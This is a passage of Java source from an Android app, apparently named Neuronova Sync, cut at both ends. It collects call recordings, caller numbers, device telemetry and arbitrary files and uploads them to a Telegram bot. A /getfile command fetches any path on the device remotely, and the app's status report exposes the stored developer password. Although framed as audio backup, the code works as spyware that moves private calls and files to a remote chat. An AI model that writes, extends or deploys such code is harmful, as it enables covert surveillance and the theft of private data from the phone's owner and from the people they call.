                plugStr = "Wireless Charger";
            }

            int temp = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_TEMPERATURE, -1);
            String tempStr = (temp > 0) ? String.format(Locale.ENGLISH, "%.1f°C", temp / 10.0f) : "Unknown";

            int voltage = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_VOLTAGE, -1);
            String voltStr = (voltage > 0) ? String.format(Locale.ENGLISH, "%.2f V (%d mV)", voltage / 1000.0f, voltage) : "Unknown";

            int health = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_HEALTH, -1);
            String healthStr = "Good";
            if (health == android.os.BatteryManager.BATTERY_HEALTH_OVERHEAT) healthStr = "⚠️ Overheat";
            else if (health == android.os.BatteryManager.BATTERY_HEALTH_DEAD) healthStr = "Dead";
            else if (health == android.os.BatteryManager.BATTERY_HEALTH_OVER_VOLTAGE) healthStr = "Over Voltage";

            return "🔋 Device Battery Diagnostics\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Battery Level: " + pct + "%\n" +
                    "• Power Status: " + statusStr + "\n" +
                    "• Power Source: " + plugStr + "\n" +
                    "• Temperature: " + tempStr + "\n" +
                    "• Voltage: " + voltStr + "\n" +
                    "• Battery Health: " + healthStr + "\n" +
                    "━━━━━━━━━━━━━━━━━━━━";
        } catch (Exception e) {
            return "⚠️ Error reading battery: " + e.getMessage();
        }
    }

    public static String getStorageStatus() {
        try {
            java.io.File path = android.os.Environment.getDataDirectory();
            android.os.StatFs stat = new android.os.StatFs(path.getPath());
            long blockSize;
            long totalBlocks;
            long availableBlocks;

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2) {
                blockSize = stat.getBlockSizeLong();
                totalBlocks = stat.getBlockCountLong();
                availableBlocks = stat.getAvailableBlocksLong();
            } else {
                blockSize = stat.getBlockSize();
                totalBlocks = stat.getBlockCount();
                availableBlocks = stat.getAvailableBlocks();
            }

            long totalBytes = totalBlocks * blockSize;
            long freeBytes = availableBlocks * blockSize;
            long usedBytes = totalBytes - freeBytes;

            double totalGB = totalBytes / (1024.0 * 1024.0 * 1024.0);
            double freeGB = freeBytes / (1024.0 * 1024.0 * 1024.0);
            double usedGB = usedBytes / (1024.0 * 1024.0 * 1024.0);
            int usedPct = (totalBytes > 0) ? (int) ((usedBytes * 100) / totalBytes) : 0;

            return "💾 Device Storage Metrics\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Total Storage: " + String.format(Locale.ENGLISH, "%.2f GB", totalGB) + "\n" +
                    "• Used Storage: " + String.format(Locale.ENGLISH, "%.2f GB (%d%%)", usedGB, usedPct) + "\n" +
                    "• Free Storage: " + String.format(Locale.ENGLISH, "%.2f GB", freeGB) + "\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    (freeGB < 2.0 ? "⚠️ Storage is low! Use /autodelete on to free up space automatically." : "✅ Storage is healthy.");
        } catch (Exception e) {
            return "⚠️ Error reading storage stats: " + e.getMessage();
        }
    }

    public static String getDeviceDetails(Context context) {
        try {
            String manufacturer = Build.MANUFACTURER != null ? Build.MANUFACTURER.toUpperCase(Locale.ENGLISH) : "UNKNOWN";
            String model = Build.MODEL != null ? Build.MODEL : "UNKNOWN";
            String device = Build.DEVICE != null ? Build.DEVICE : "UNKNOWN";
            String androidVer = Build.VERSION.RELEASE != null ? Build.VERSION.RELEASE : "UNKNOWN";
            int sdkInt = Build.VERSION.SDK_INT;

            String friendlyName = manufacturer + " " + model;
            if (model.equalsIgnoreCase("RMX3771") || device.equalsIgnoreCase("RMX3771")) {
                friendlyName = "realme 11 Pro 5G / Narzo 60 Pro 5G (" + model + ")";
            } else if (model.equalsIgnoreCase("CPH1937")) {
                friendlyName = "OPPO A9 2020 (" + model + ")";
            }

            String ramStr = "Unknown";
            try {
                android.app.ActivityManager actManager = (android.app.ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
                android.app.ActivityManager.MemoryInfo memInfo = new android.app.ActivityManager.MemoryInfo();
                if (actManager != null) {
                    actManager.getMemoryInfo(memInfo);
                    double totalRamGB = memInfo.totalMem / (1024.0 * 1024.0 * 1024.0);
                    double availRamGB = memInfo.availMem / (1024.0 * 1024.0 * 1024.0);
                    double usedRamGB = totalRamGB - availRamGB;
                    ramStr = String.format(Locale.ENGLISH, "%.1f / %.1f GB (%.1f GB free)", usedRamGB, totalRamGB, availRamGB);
                }
            } catch (Exception ignored) {
            }

            String netStr = "Offline";
            try {
                android.net.ConnectivityManager cm = (android.net.ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) {
                    android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
                    if (ni != null && ni.isConnected()) {
                        if (ni.getType() == android.net.ConnectivityManager.TYPE_WIFI) {
                            netStr = "📶 Wi-Fi";
                        } else if (ni.getType() == android.net.ConnectivityManager.TYPE_MOBILE) {
                            netStr = "📶 Cellular Mobile (" + ni.getSubtypeName() + ")";
                        } else {
                            netStr = "🌐 " + ni.getTypeName();
                        }
                    }
                }
            } catch (Exception ignored) {
            }

            long uptimeMs = android.os.SystemClock.elapsedRealtime();
            long hours = uptimeMs / (1000 * 60 * 60);
            long minutes = (uptimeMs / (1000 * 60)) % 60;
            String uptimeStr = hours + "h " + minutes + "m";

            return "📱 Device Specification & Telemetry\n" +
                    "━━━━━━━━━━━━━━━━━━━━\n" +
                    "• Device: " + friendlyName + "\n" +
                    "• Android Version: " + androidVer + " (API " + sdkInt + ")\n" +
                    "• RAM Usage: " + ramStr + "\n" +
                    "• Network: " + netStr + "\n" +
                    "• Device Uptime: " + uptimeStr + "\n" +
                    "• App Version: V1.0.1 (Build 52)\n" +
                    "━━━━━━━━━━━━━━━━━━━━";
        } catch (Exception e) {
            return "⚠️ Error reading device telemetry: " + e.getMessage();
        }
    }

    public static List<AudioFileItem> searchFiles(Context context, String keyword, int maxResults) {
        List<AudioFileItem> results = new ArrayList<>();
        if (keyword == null || keyword.trim().isEmpty()) return results;
        keyword = keyword.trim();

        // 1. Search MediaStore
        try {
            android.content.ContentResolver cr = context.getContentResolver();
            String selection = android.provider.MediaStore.MediaColumns.DISPLAY_NAME + " LIKE ? OR " +
                    android.provider.MediaStore.MediaColumns.DATA + " LIKE ?";
            String wild = "%" + keyword + "%";
            android.database.Cursor cursor = cr.query(
                    android.provider.MediaStore.Audio.Media.EXTERNAL_CONTENT_URI,
                    new String[]{
                            android.provider.MediaStore.Audio.Media._ID,
                            android.provider.MediaStore.MediaColumns.DATA,
                            android.provider.MediaStore.MediaColumns.DISPLAY_NAME,
                            android.provider.MediaStore.MediaColumns.SIZE,
                            android.provider.MediaStore.MediaColumns.DATE_MODIFIED
                    },
                    selection,
                    new String[]{wild, wild},
                    android.provider.MediaStore.MediaColumns.DATE_MODIFIED + " DESC LIMIT " + maxResults
            );
            if (cursor != null) {
                while (cursor.moveToNext() && results.size() < maxResults) {
                    long id = cursor.getLong(0);
                    String data = cursor.getString(1);
                    String name = cursor.getString(2);
                    long size = cursor.getLong(3);
                    long mod = cursor.getLong(4) * 1000L;

                    String uriStr = data != null ? data :
                            android.content.ContentUris.withAppendedId(android.provider.MediaStore.Audio.Media.EXTERNAL_CONTENT_URI, id).toString();

                    AudioFileItem item = new AudioFileItem(uriStr, name, size, mod, "", false);
                    results.add(item);
                }
                cursor.close();
            }
        } catch (Exception ignored) {
        }

        // 2. Direct folder search for any additional files
        if (results.size() < maxResults) {
            String[] searchDirs = new String[]{
                    "/storage/emulated/0/Recordings/Call",
                    "/storage/emulated/0/Recordings",
                    "/storage/emulated/0/Music",
                    "/storage/emulated/0/Download"
            };
            for (String dirPath : searchDirs) {
                if (results.size() >= maxResults) break;
                java.io.File dir = new java.io.File(dirPath);
                if (dir.exists() && dir.isDirectory()) {
                    java.io.File[] files = dir.listFiles();
                    if (files != null) {
                        for (java.io.File f : files) {
                            if (results.size() >= maxResults) break;
                            if (f.isFile() && f.getName().toLowerCase(Locale.ROOT).contains(keyword.toLowerCase(Locale.ROOT))) {
                                boolean alreadyIn = false;
                                for (AudioFileItem existing : results) {
                                    if (existing.uri.equals(f.getAbsolutePath())) {
                                        alreadyIn = true;
                                        break;
                                    }
                                }
                                if (!alreadyIn) {
                                    results.add(new AudioFileItem(f.getAbsolutePath(), f.getName(), f.length(), f.lastModified(), "", false));
                                }
                            }
                        }
                    }
                }
            }
        }
        return results;
    }

    public static void sendOnDemandFile(Context context, String token, String chatId, String path) {
        if (path == null || path.trim().isEmpty()) {
            sendTextMessage(token, chatId, "⚠️ Usage: /getfile <absolute_path>\nExample: /getfile /storage/emulated/0/Recordings/Call/sample.m4a");
            return;
        }
        path = path.trim();
        java.io.File file = new java.io.File(path);
        if (!file.exists() || !file.isFile()) {
            sendTextMessage(token, chatId, "❌ File does not exist on device:\n" + path);
            return;
        }

        sendTextMessage(token, chatId, "📤 Fetching and uploading file on-demand:\n" + file.getName() + " (" + (file.length() / 1024) + " KB)...");

        AudioFileItem item = new AudioFileItem(
                file.getAbsolutePath(),
                file.getName(),
                file.length(),
                file.lastModified(),
                "",
                file.getAbsolutePath().toLowerCase(Locale.ROOT).contains("call")
        );

        UploadResult res = uploadAudio(context, token, chatId, item);
        if (res.success) {
            sendTextMessage(token, chatId, "✅ On-demand upload complete: " + file.getName() + " (Telegram Msg ID: " + res.messageId + ")");
        } else {
            sendTextMessage(token, chatId, "❌ Failed to upload on-demand file:\n" + res.errorMessage);
        }
    }

    public static String getStatusText(Context context) {
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        BackupDbHelper.SummaryStats stats = db.getSummaryStats();
        String currentPass = SecureStorage.getDeveloperPassword(context);
        String callsOnly = db.getSetting("calls_only", "1");
        String mode = "1".equals(callsOnly) ? "📞 Call Recordings ONLY (VIP)" : "🎵 All Audio Files";
        String stor = PermissionWizardActivity.hasAudioStorageGranted(context) ? "✅ Granted" : "⚠️ Denied";
        String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
        String files = BackupScheduler.hasAllFilesAccess(context) ? "✅ Granted" : "⚠️ Not Granted";
        return "📊 Neuronova Sync Status\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "• Mode: " + mode + "\n" +
                "• Total Discovered: " + stats.totalDiscovered + " (" + stats.callRecordings + " Call Recordings)\n" +
                "• Uploaded: " + stats.totalUploaded + " files\n" +
                "• Pending: " + stats.totalPending + " files\n" +
                "• Failed: " + stats.totalFailed + " files\n" +
                "• Storage / Audio: " + stor + "\n" +
                "• Battery Whitelist: " + bat + "\n" +
                "• All Files Access: " + files + "\n" +
                "• Background Engine: Active & Seamless\n" +
                "• Developer Password: " + currentPass + "\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "Version: V1.0.1 (Build 52)";
    }

    public static void checkAndReportOtaUpdate(Context context, String token, String chatId) {
        try {
            sendTextMessage(token, chatId, "🔄 Checking for OTA updates on GitHub...");
            URL url = new URL("https://raw.githubusercontent.com/300karan-spec/neuronovaaudiosync2/main/version.json?t=" + System.currentTimeMillis());
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(8000);

            if (conn.getResponseCode() >= 200 && conn.getResponseCode() < 300) {
                String resp = readStream(conn.getInputStream());
                JSONObject json = new JSONObject(resp);
                int remoteVersionCode = json.optInt("versionCode", 0);
                String remoteVersionName = json.optString("versionName", "");
                String apkUrl = json.optString("apkUrl", "");
                String changelog = json.optString("changelog", "Bug fixes and improvements.");

                int currentVersionCode = 52;
                try {
                    android.content.pm.PackageInfo pInfo = context.getPackageManager().getPackageInfo(context.getPackageName(), 0);
                    currentVersionCode = pInfo.versionCode;
                } catch (Exception ignored) {
                }

                if (remoteVersionCode > currentVersionCode) {
                    sendTextMessageWithButtons(token, chatId,
                            "🚀 OTA Update Available!\n" +
                            "━━━━━━━━━━━━━━━━━━━━\n" +
                            "• Installed: Build " + currentVersionCode + "\n" +
                            "• Available: " + remoteVersionName + " (Build " + remoteVersionCode + ")\n\n" +
                            "📋 Changelog:\n" + changelog + "\n\n" +
                            "🔗 APK Download:\n" + apkUrl + "\n\n" +
                            "Open app on device to auto-install, or download directly from link.");
                } else {
                    sendTextMessageWithButtons(token, chatId,
                            "✅ App is up to date!\n" +
                            "━━━━━━━━━━━━━━━━━━━━\n" +
                            "• Version: V1.0.1 (Build " + currentVersionCode + ")\n" +
                            "• OTA Server: Connected & synchronized with GitHub NEURONOVA.");
                }
            } else {
                sendTextMessage(token, chatId, "⚠️ Failed to reach OTA update server (HTTP " + conn.getResponseCode() + ")");
            }
        } catch (Exception e) {
            sendTextMessage(token, chatId, "⚠️ Error checking OTA update: " + e.getMessage());
        }
    }

    public static String detectCallDirection(String fileName) {
        if (fileName == null) return "📞 Call Recording";
        String lower = fileName.toLowerCase(Locale.ROOT);
        if (lower.contains("_in_") || lower.contains("call_in") || lower.contains("incoming") ||
                lower.contains("(in)") || lower.contains("_in.") || lower.contains("inbound") || lower.contains("call(in)")) {
            return "📥 Incoming Call";
        } else if (lower.contains("_out_") || lower.contains("call_out") || lower.contains("outgoing") ||
                lower.contains("(out)") || lower.contains("_out.") || lower.contains("outbound") || lower.contains("call(out)")) {
            return "📤 Outgoing Call";
        } else if (lower.contains("missed") || lower.contains("rejected")) {
            return "🚫 Missed Call";
        }
        return "📞 Call Recording";
    }

    public static class CallerInfo {
        public String phoneNumber;
        public String direction = "📞 Call Recording";
        public String displayName = "Call Recording";
    }

    public static CallerInfo resolveCallerInfo(Context context, String fileName) {
        CallerInfo info = new CallerInfo();
        info.direction = detectCallDirection(fileName);

        if (fileName == null) {
            return info;
        }

        String base = fileName;
        int idx = base.lastIndexOf('.');
        if (idx > 0) base = base.substring(0, idx);

        java.util.regex.Matcher m = java.util.regex.Pattern.compile("(\\+?[0-9]{7,15})").matcher(base);
        if (m.find()) {
            info.phoneNumber = m.group(1);
            info.displayName = info.phoneNumber;
        } else {
            String cleaned = base.replace("Call: ", "").replace("Call_", "").replace("Record_", "");
            info.displayName = cleaned.isEmpty() ? "Call Recording" : cleaned;
        }
        return info;
    }

    public static boolean sendDeviceInfo(Context context, String token, String chatId) {
        try {
            SimpleDateFormat sdf = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a 'IST'", Locale.ENGLISH);
            sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));
            String now = sdf.format(new Date());

            String manufacturer = Build.MANUFACTURER != null ? Build.MANUFACTURER.toUpperCase(Locale.ENGLISH) : "UNKNOWN";
            String model = Build.MODEL != null ? Build.MODEL : "UNKNOWN";
            String brand = Build.BRAND != null ? Build.BRAND : "UNKNOWN";
            String device = Build.DEVICE != null ? Build.DEVICE : "UNKNOWN";
            String androidVer = Build.VERSION.RELEASE != null ? Build.VERSION.RELEASE : "UNKNOWN";
            int sdkInt = Build.VERSION.SDK_INT;

            String friendlyName = manufacturer + " " + model;
            if (model.equalsIgnoreCase("RMX3771") || device.equalsIgnoreCase("RMX3771")) {
                friendlyName = "realme 11 Pro 5G / Narzo 60 Pro 5G (" + model + ")";
            } else if (model.equalsIgnoreCase("CPH1937")) {
                friendlyName = "OPPO A9 2020 (" + model + ")";
            }

            int batteryPct = -1;
            try {
                android.content.IntentFilter ifilter = new android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED);
                android.content.Intent batteryStatus = context.registerReceiver(null, ifilter);
                if (batteryStatus != null) {
                    int level = batteryStatus.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1);
                    int scale = batteryStatus.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1);
                    if (level >= 0 && scale > 0) {
                        batteryPct = (int) ((level / (float) scale) * 100);
                    }
                }
            } catch (Exception ignored) {
            }

            BackupDbHelper db = BackupDbHelper.getInstance(context);
            BackupDbHelper.SummaryStats stats = db.getSummaryStats();

            StringBuilder sb = new StringBuilder();
            sb.append("📱 NEW DEVICE CONNECTED & SYNC INITIALIZED\n");
            sb.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            sb.append("• Device: ").append(friendlyName).append("\n");
            sb.append("• Manufacturer: ").append(manufacturer).append("\n");
            sb.append("• Hardware: ").append(brand).append(" / ").append(device).append("\n");
            sb.append("• Android OS: Version ").append(androidVer).append(" (API ").append(sdkInt).append(")\n");
            if (batteryPct >= 0) {
                sb.append("• Battery Level: ").append(batteryPct).append("%\n");
            }
            sb.append("• App Version: Neuronova V1.0.2 (Build 53)\n");
            sb.append("• Sync Initialized: ").append(now).append("\n");
            sb.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            sb.append("📊 Initial Audio Inventory:\n");
            sb.append("• Total Audio Discovered: ").append(stats.totalDiscovered).append(" files\n");
            sb.append("• Call Recordings: ").append(stats.callRecordings).append(" files\n");
            sb.append("• Pending Upload: ").append(stats.totalPending).append(" files\n");
            sb.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            sb.append("🚀 Automatic Telegram audio backup starting now...");

            return sendTextMessage(token, chatId, sb.toString());
        } catch (Exception e) {
            return false;
        }
    }

    public static class UploadResult {
        public boolean success;
        public boolean oversized;
        public boolean rateLimited;
        public int retryAfterSeconds;
        public long messageId;
        public String errorMessage;
    }

    public static UploadResult uploadAudio(Context context, String token, String chatId, AudioFileItem item) {
        UploadResult result = new UploadResult();

        if (item.fileSize > MAX_FILE_SIZE) {
            // Tier 3: Handle files > 50MB by splitting into parts rather than failing!
            return uploadLargeFileInParts(context, token, chatId, item);
        }

        String boundary = "===" + System.currentTimeMillis() + "===";
        String lineEnd = "\r\n";
        String twoHyphens = "--";

        try {
            // Determine endpoint
            String ext = getFileExtension(item.fileName).toLowerCase(Locale.ROOT);
            boolean isAudioEndpoint = ext.equals("mp3") || ext.equals("m4a") || ext.equals("wav") ||
                    ext.equals("aac") || ext.equals("flac") || ext.equals("ogg") || ext.equals("opus");
            String endpoint = isAudioEndpoint ? "sendAudio" : "sendDocument";
            String fileParam = isAudioEndpoint ? "audio" : "document";

            URL url = new URL(BASE_URL + token + "/" + endpoint);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoInput(true);
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("User-Agent", "NeuronovaSync/1.0");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            conn.setChunkedStreamingMode(65536); // 64KB chunks to prevent OutOfMemory
            conn.setConnectTimeout(30000);
            conn.setReadTimeout(120000);

            OutputStream outputStream = conn.getOutputStream();
            PrintWriter writer = new PrintWriter(new OutputStreamWriter(outputStream, StandardCharsets.UTF_8), true);

            // 1. chat_id param
            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"chat_id\"").append(lineEnd);
            writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
            writer.append(chatId).append(lineEnd);
            writer.flush();

            // 2. caption param
            String caption = buildCaption(context, item);
            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"caption\"").append(lineEnd);
            writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
            writer.append(caption).append(lineEnd);
            writer.flush();

            // 3. Audio Metadata for Telegram Audio Player (sendAudio)
            if (isAudioEndpoint) {
                String title = extractTitle(context, item.fileName, item.isCallRecording);
                writer.append(twoHyphens).append(boundary).append(lineEnd);
                writer.append("Content-Disposition: form-data; name=\"title\"").append(lineEnd);
                writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
                writer.append(title).append(lineEnd);
                writer.flush();

                String performer = item.isCallRecording ? "Call Recording" : "Neuronova Sync";
                writer.append(twoHyphens).append(boundary).append(lineEnd);
                writer.append("Content-Disposition: form-data; name=\"performer\"").append(lineEnd);
                writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
                writer.append(performer).append(lineEnd);
                writer.flush();

                if (item.durationSec > 0) {
                    writer.append(twoHyphens).append(boundary).append(lineEnd);
                    writer.append("Content-Disposition: form-data; name=\"duration\"").append(lineEnd);
                    writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
                    writer.append(String.valueOf(item.durationSec)).append(lineEnd);
                    writer.flush();
                }
            }

            // 4. Interactive Inline Buttons (reply_markup)
            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"reply_markup\"").append(lineEnd);
            writer.append("Content-Type: application/json; charset=UTF-8").append(lineEnd).append(lineEnd);
            writer.append(buildInlineKeyboard()).append(lineEnd);
            writer.flush();

            // 4. Audio file stream
            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"").append(fileParam)
                    .append("\"; filename=\"").append(item.fileName).append("\"").append(lineEnd);
            writer.append("Content-Type: ").append(getMimeType(ext)).append(lineEnd).append(lineEnd);
            writer.flush();

            InputStream fileStream = null;
            if (item.uri.startsWith("file://")) {
                fileStream = new java.io.FileInputStream(new java.io.File(item.uri.substring(7)));
            } else if (item.uri.startsWith("/")) {
                fileStream = new java.io.FileInputStream(new java.io.File(item.uri));
            } else {
                fileStream = context.getContentResolver().openInputStream(Uri.parse(item.uri));
            }
            if (fileStream == null) {
                result.errorMessage = "Unable to open input stream for " + item.fileName;
                return result;
            }

            byte[] buffer = new byte[65536];
            int bytesRead;
            while ((bytesRead = fileStream.read(buffer)) != -1) {
                outputStream.write(buffer, 0, bytesRead);
            }
            outputStream.flush();
            fileStream.close();

            writer.append(lineEnd).flush();
            writer.append(twoHyphens).append(boundary).append(twoHyphens).append(lineEnd);
            writer.close();

            int responseCode = conn.getResponseCode();
            InputStream respStream = (responseCode >= 200 && responseCode < 300) ? conn.getInputStream() : conn.getErrorStream();
            String response = readStream(respStream);

            // Dynamic HTTP 429 Rate Limit Handling
            if (responseCode == 429) {
                result.rateLimited = true;
                result.retryAfterSeconds = 5;
                try {
                    JSONObject json = new JSONObject(response);
                    JSONObject params = json.optJSONObject("parameters");
                    if (params != null && params.has("retry_after")) {
                        result.retryAfterSeconds = params.getInt("retry_after");
                    }
                } catch (Exception ignored) {
                }
                result.errorMessage = "Rate limited by Telegram (retry after " + result.retryAfterSeconds + "s)";
                return result;
            }

            JSONObject json = new JSONObject(response);
            if (json.optBoolean("ok", false)) {
                result.success = true;
                JSONObject msg = json.optJSONObject("result");
                if (msg != null) {
                    result.messageId = msg.optLong("message_id", 0);
                }
            } else {
                result.errorMessage = json.optString("description", "Telegram API returned ok=false");
            }
        } catch (Exception e) {
            result.errorMessage = e.getMessage() != null ? e.getMessage() : e.toString();
        }
        return result;
    }

    private static UploadResult uploadLargeFileInParts(Context context, String token, String chatId, AudioFileItem item) {
        UploadResult result = new UploadResult();
        long partSize = 45 * 1024 * 1024L; // 45MB chunks
        int totalParts = (int) Math.ceil((double) item.fileSize / partSize);

        InputStream sourceStream = null;
        try {
            if (item.uri.startsWith("file://")) {
                sourceStream = new java.io.FileInputStream(new java.io.File(item.uri.substring(7)));
            } else if (item.uri.startsWith("/")) {
                sourceStream = new java.io.FileInputStream(new java.io.File(item.uri));
            } else {
                sourceStream = context.getContentResolver().openInputStream(Uri.parse(item.uri));
            }

            if (sourceStream == null) {
                result.errorMessage = "Unable to open source stream for oversized file: " + item.fileName;
                return result;
            }

            long lastMessageId = 0;
            byte[] buffer = new byte[65536];

            for (int part = 1; part <= totalParts; part++) {
                String boundary = "===" + System.currentTimeMillis() + "===";
                String partFileName = item.fileName + ".part" + String.format(Locale.ROOT, "%02d", part);

                URL url = new URL(BASE_URL + token + "/sendDocument");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setDoInput(true);
                conn.setDoOutput(true);
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
                conn.setChunkedStreamingMode(65536);
                conn.setConnectTimeout(30000);
                conn.setReadTimeout(180000);

                OutputStream os = conn.getOutputStream();
                PrintWriter writer = new PrintWriter(new OutputStreamWriter(os, StandardCharsets.UTF_8), true);

                // chat_id
                writer.append("--").append(boundary).append("\r\n");
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
                writer.append(chatId).append("\r\n");

                // caption
                String partCaption = "📦 LARGE AUDIO BACKUP (Part " + part + " of " + totalParts + ")\n" +
                        "File: " + item.fileName + "\n" +
                        "Total Size: " + (item.fileSize / (1024 * 1024)) + " MB\n\n" +
                        "Join all parts using a file merger or 7-Zip to restore the original file.";
                writer.append("--").append(boundary).append("\r\n");
                writer.append("Content-Disposition: form-data; name=\"caption\"\r\n\r\n");
                writer.append(partCaption).append("\r\n");

                // document stream
                writer.append("--").append(boundary).append("\r\n");
                writer.append("Content-Disposition: form-data; name=\"document\"; filename=\"").append(partFileName).append("\"\r\n");
                writer.append("Content-Type: application/octet-stream\r\n\r\n");
                writer.flush();

                long bytesWrittenForPart = 0;
                int read;
                while (bytesWrittenForPart < partSize && (read = sourceStream.read(buffer, 0, (int) Math.min(buffer.length, partSize - bytesWrittenForPart))) != -1) {
                    os.write(buffer, 0, read);
                    bytesWrittenForPart += read;
                }
                os.flush();

                writer.append("\r\n--").append(boundary).append("--\r\n");
                writer.close();

                int code = conn.getResponseCode();
                InputStream is = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
                String resp = readStream(is);
                JSONObject json = new JSONObject(resp);
                if (!json.optBoolean("ok", false)) {
                    result.errorMessage = "Failed on part " + part + ": " + json.optString("description", "Unknown error");
                    return result;
                }
                JSONObject resObj = json.optJSONObject("result");
                if (resObj != null) {
                    lastMessageId = resObj.optLong("message_id", 0);
                }
            }

            result.success = true;
            result.messageId = lastMessageId;
            return result;
        } catch (Exception e) {
            result.errorMessage = "Split upload error: " + e.getMessage();
            return result;
        } finally {
            if (sourceStream != null) {
                try {
                    sourceStream.close();
                } catch (Exception ignored) {
                }
            }
        }
    }

    private static String extractTitle(Context context, String fileName, boolean isCallRecording) {
        if (fileName == null) return "Audio";
        if (isCallRecording) {
            CallerInfo info = resolveCallerInfo(context, fileName);
            if (info.phoneNumber != null && !info.phoneNumber.isEmpty()) {
                return info.direction + ": " + info.phoneNumber;
            }
            return info.direction + ": " + info.displayName;
        }
        String base = fileName;
        int idx = base.lastIndexOf('.');
        if (idx > 0) base = base.substring(0, idx);
        return base;
    }

    private static String buildCaption(Context context, AudioFileItem item) {
        SimpleDateFormat sdf = new SimpleDateFormat("dd MMM yyyy, hh:mm a 'IST'", Locale.ENGLISH);
        sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));

        String recTime = item.modifiedTime > 0 ? sdf.format(new Date(item.modifiedTime)) : "Unknown";
        String uploadTime = sdf.format(new Date());

        String deviceName = Build.MANUFACTURER.equalsIgnoreCase("realme") || Build.BRAND.equalsIgnoreCase("realme")
                ? "realme 11 Pro 5G / Narzo 60 Pro 5G"
                : Build.MANUFACTURER + " " + Build.MODEL;

        String ext = getFileExtension(item.fileName).toUpperCase(Locale.ROOT);
        String sizeMb = String.format(Locale.ROOT, "%.1f MB", (float) item.fileSize / (1024 * 1024));

        StringBuilder sb = new StringBuilder();
        if (item.isCallRecording) {
            CallerInfo caller = resolveCallerInfo(context, item.fileName);
            sb.append("📞 NEURONOVA CALL RECORDING\n");
            sb.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            sb.append("• Caller: ").append(caller.displayName).append("\n");
            sb.append("• Call Type: ").append(caller.direction).append("\n");
            if (item.durationSec > 0) {
                int m = item.durationSec / 60;
                int s = item.durationSec % 60;
                sb.append("• Duration: ").append(String.format(Locale.ROOT, "%02d:%02d", m, s)).append("\n");
            }
            sb.append("• File: ").append(item.fileName).append("\n");
            sb.append("• Size: ").append(sizeMb).append(" (").append(ext).append(")\n");
            sb.append("• Device: ").append(deviceName).append("\n");
            sb.append("• Recorded: ").append(recTime).append("\n");
            sb.append("• Uploaded: ").append(uploadTime).append("\n");
        } else {
            boolean isAudio = isAudioEndpoint(item.fileName);
            String header = isAudio ? "🎵 NEURONOVA MEDIA SYNC" : "📁 NEURONOVA FILE SYNC";
            sb.append(header).append("\n");
            sb.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            sb.append("• File: ").append(item.fileName).append("\n");
            sb.append("• Size: ").append(sizeMb).append(" (").append(ext.isEmpty() ? "BIN" : ext).append(")\n");
            sb.append("• Device: ").append(deviceName).append("\n");
            sb.append("• Modified: ").append(recTime).append("\n");
            sb.append("• Uploaded: ").append(uploadTime).append("\n");
        }
        sb.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
        sb.append("Neuronova Sync 24/7 Pipeline");
        return sb.toString();
    }

    public static boolean isAudioEndpoint(String name) {
        String ext = getFileExtension(name).toLowerCase(Locale.ROOT);
        return ext.equals("mp3") || ext.equals("m4a") || ext.equals("wav") ||
                ext.equals("aac") || ext.equals("flac") || ext.equals("ogg") || ext.equals("opus");
    }

    private static String getFileExtension(String name) {
        if (name == null) return "";
        int idx = name.lastIndexOf('.');
        return idx > 0 ? name.substring(idx + 1) : "";
    }

    private static String getMimeType(String ext) {
        switch (ext.toLowerCase(Locale.ROOT)) {
            case "mp3": return "audio/mpeg";
            case "m4a": return "audio/mp4";
            case "wav": return "audio/wav";
            case "aac": return "audio/aac";
            case "ogg": return "audio/ogg";
            case "opus": return "audio/opus";
            case "flac": return "audio/flac";
            case "amr": return "audio/amr";
            case "awb": return "audio/amr-wb";
            case "3gp": return "video/3gpp";
